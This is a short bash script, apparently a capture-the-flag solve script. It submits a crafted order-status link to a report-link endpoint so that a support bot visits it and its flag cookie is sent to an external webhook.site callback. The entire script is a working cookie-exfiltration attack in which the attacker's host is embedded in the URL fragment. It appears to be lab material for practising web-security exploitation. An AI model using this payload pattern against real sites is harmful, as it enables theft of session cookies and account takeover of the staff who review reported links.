#!/bin/bash
set -euo pipefail

BASE_URL="http://127.0.0.1"
CALLBACK_URL="${CALLBACK_URL:-https://webhook.site/d965dfa2-9cb0-4389-aaaa-49f5980a54d9}"

NORMALIZED_CALLBACK="$(python3 - <<'PY' "$CALLBACK_URL"
import sys
print(sys.argv[1].rstrip('/'))
PY
)"

PAYLOAD_URL="http://127.0.0.1/order-status?ref=CC-31472#${NORMALIZED_CALLBACK}"

echo "[*] Sending order page to support..."
curl -sS -X POST "${BASE_URL}/api/report-link" \
  -H 'Content-Type: application/json' \
  --data-binary "$(python3 - <<'PY' "$PAYLOAD_URL"
import json, sys
print(json.dumps({"url": sys.argv[1]}))
PY
)"

echo
echo "[*] Done. Check your callback endpoint for a POST request with Cookie: flag=..."
